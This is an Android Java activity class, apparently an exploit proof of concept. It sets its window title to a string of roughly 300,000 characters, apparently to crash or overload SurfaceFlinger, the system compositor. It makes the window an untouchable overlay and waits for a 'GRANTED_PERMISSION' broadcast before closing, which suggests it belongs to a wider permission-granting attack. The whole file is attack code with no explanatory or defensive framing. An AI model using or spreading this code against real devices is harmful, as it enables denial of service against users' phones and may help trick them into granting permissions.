package com.surfaceflinger.bomb;

import android.app.Activity;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.graphics.PixelFormat;
import android.os.Bundle;
import android.view.WindowManager;
import android.widget.Toast;

import androidx.annotation.Nullable;

public class SurfaceFlingerBombActivity extends Activity {

    public static String getBomb() {
        StringBuilder str = new StringBuilder();
        for (int i=0;i<100;i++) str.append("a");
        StringBuilder stringBuilder = new StringBuilder();

        for (int i=0;i<3*1024;i++) {
            stringBuilder.append(str);
        }

        return stringBuilder.toString();
    }

    public void initBomb() {
        getWindow().getAttributes().setTitle(getBomb());
        getWindow().getAttributes().flags = WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE|
                WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE| WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL;
    }

    @Override
    protected void onCreate(@Nullable Bundle savedInstanceState) {
        initBomb();

        super.onCreate(savedInstanceState);
        setContentView(R.layout.bomb_overlay);

        IntentFilter intentFilter = new IntentFilter("GRANTED_PERMISSION");
        registerReceiver(new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                System.out.println("GRANT RECVED");
                Toast.makeText(SurfaceFlingerBombActivity.this, "PERMISSION GRANTED", Toast.LENGTH_LONG);
                finish();
            }
        }, intentFilter, RECEIVER_EXPORTED);
    }
}